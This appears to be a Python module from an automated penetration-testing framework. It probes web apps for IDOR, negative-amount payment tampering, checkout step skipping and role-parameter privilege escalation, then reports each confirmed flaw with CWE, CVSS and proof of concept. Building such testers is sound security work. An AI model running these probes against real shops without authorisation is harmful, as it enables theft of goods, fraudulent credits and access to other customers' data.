"""
M02-03 — Business logic & access control. These are flaws where the app works
"correctly" syntactically but violates its own rules, so they can only be proven by
comparing authorised vs unauthorised outcomes (M04-02), never by a scanner signature.

  * Horizontal IDOR (CWE-639): read another user's order object by changing the id.
  * Business-logic price/amount tampering (CWE-840): a negative amount yields a credit.
  * Multi-step workflow skipping (CWE-841): confirm an order without the payment step.
  * Vertical privilege escalation (CWE-269): a tamperable role grants the admin view.
"""

from __future__ import annotations

from ..verify.results import Candidate, Evidence, VerificationResult
from .base import AttackContext, AttackModule

OUR_USER = "s.customer"      # the identity we legitimately control in the scenario


class BusinessLogicModule(AttackModule):
    name = "business_logic"
    vectors = ("idor", "business_logic", "privesc", "workflow_skip")

    def run(self, ctx: AttackContext) -> list[Candidate]:
        out: list[Candidate] = []
        base = ctx.base_url.rstrip("/")

        # ---- Horizontal IDOR on /order/<id> -------------------------------
        r_ours = ctx.transport.get(f"{base}/order/1", stage="exploitation")
        r_other = ctx.transport.get(f"{base}/order/2", stage="exploitation")
        if r_ours.ok and r_other.ok:
            import json as _json
            try:
                other = _json.loads(r_other.text)
            except Exception:
                other = {}
            owner = other.get("owner")
            if owner and owner != OUR_USER:
                ctx.memory.add_endpoint("GET", f"{base}/order/2",
                                        note="IDOR: other user's order", step=1)
                out.append(Candidate(
                    vector="idor",
                    asset_id=ctx.asset.asset_id,
                    title="Horizontal IDOR on /order/<id>",
                    description=(
                        f"Order objects on {ctx.asset.hostname} are returned by id with no "
                        f"ownership check. As '{OUR_USER}' we read order id=2 owned by "
                        f"'{owner}'."
                    ),
                    cwe="CWE-639",
                    stride="information_disclosure",
                    mitre_attack_id="T1190",
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
                    cvss_score=6.5,
                    severity="high",
                    poc=f"GET {base}/order/2 -> 200 returns order owned by '{owner}', not '{OUR_USER}'",
                    verification=VerificationResult(
                        True,
                        "authorised-vs-unauthorised object access comparison",
                        [Evidence(request=f"GET {base}/order/2",
                                  observation=f"read object owned by {owner!r} (not ours)",
                                  response_excerpt=r_other.text[:160])],
                    ),
                ))

        # ---- Price/amount tampering on /pay -------------------------------
        r_pay = ctx.transport.post(f"{base}/pay", stage="exploitation",
                                   json={"amount": -100, "price": -100})
        import json as _json
        try:
            pay = _json.loads(r_pay.text)
        except Exception:
            pay = {}
        if pay.get("status") == "credit_issued":
            out.append(Candidate(
                vector="business_logic",
                asset_id=ctx.asset.asset_id,
                title="Business-logic flaw: negative amount yields a credit on /pay",
                description=(
                    f"/pay on {ctx.asset.hostname} trusts the client-supplied amount/price "
                    f"with no server-side validation; a negative amount issues a credit to "
                    f"the attacker instead of charging them."
                ),
                cwe="CWE-840",
                stride="tampering",
                mitre_attack_id="T1565.001",
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N",
                cvss_score=7.1,
                severity="high",
                poc=f'POST {base}/pay {{"amount":-100,"price":-100}} -> {pay}',
                verification=VerificationResult(
                    True,
                    "business-rule violation observed (negative charge accepted as credit)",
                    [Evidence(request=f"POST {base}/pay amount=-100",
                              observation=f"server response: {pay}")],
                ),
            ))

        # ---- Vertical privilege escalation on /admin ----------------------
        r_denied = ctx.transport.get(f"{base}/admin", stage="exploitation")
        r_esc = ctx.transport.get(f"{base}/admin?role=admin", stage="post_exploitation")
        if r_denied.status == 403 and r_esc.ok and "secret_dashboard" in r_esc.text:
            out.append(Candidate(
                vector="privesc",
                asset_id=ctx.asset.asset_id,
                title="Vertical privilege escalation via tamperable role on /admin",
                description=(
                    f"The admin view on {ctx.asset.hostname} authorises on a client-controlled "
                    f"'role' value; setting role=admin bypasses access control (default 403 -> 200)."
                ),
                cwe="CWE-269",
                stride="elevation_of_privilege",
                mitre_attack_id="T1548",
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
                cvss_score=8.1,
                severity="critical",
                poc=f"GET {base}/admin -> 403; GET {base}/admin?role=admin -> 200 (admin dashboard)",
                verification=VerificationResult(
                    True,
                    "privilege boundary crossed (403 without role, 200 admin view with tampered role)",
                    [Evidence(request=f"GET {base}/admin?role=admin",
                              observation="returned admin-only secret_dashboard",
                              response_excerpt=r_esc.text[:160])],
                ),
            ))

        # ---- Multi-step workflow skipping on /checkout --------------------
        # The intended flow is /checkout/start (payment) THEN /checkout/confirm. We POST
        # straight to confirm, skipping the payment step, and check it still confirms.
        r_confirm = ctx.transport.post(f"{base}/checkout/confirm", stage="exploitation")
        try:
            confirm = _json.loads(r_confirm.text)
        except Exception:
            confirm = {}
        if (r_confirm.ok and confirm.get("status") == "order_confirmed"
                and confirm.get("payment_step_completed") is False):
            ctx.memory.note(f"workflow skip proven: order {confirm.get('order_id')} confirmed "
                            f"without the payment step")
            out.append(Candidate(
                vector="workflow_skip",
                asset_id=ctx.asset.asset_id,
                title="Multi-step workflow skipping: order confirmed without payment step",
                description=(
                    f"The checkout on {ctx.asset.hostname} does not enforce step order. Posting "
                    f"directly to /checkout/confirm — without ever calling /checkout/start (the "
                    f"payment step) — still returns a confirmed order, so an attacker obtains "
                    f"goods without paying."
                ),
                cwe="CWE-841",
                stride="tampering",
                mitre_attack_id="T1565.001",
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N",
                cvss_score=7.1,
                severity="high",
                poc=(
                    f"POST {base}/checkout/confirm  (no prior /checkout/start) -> "
                    f"status=order_confirmed, payment_step_completed=False"
                ),
                verification=VerificationResult(
                    True,
                    "workflow-order check (confirm succeeded with payment_step_completed=False)",
                    [Evidence(request=f"POST {base}/checkout/confirm (step skipped)",
                              observation=f"server response: {confirm}")],
                    detail="required prior step (/checkout/start) not enforced",
                ),
            ))
        return out
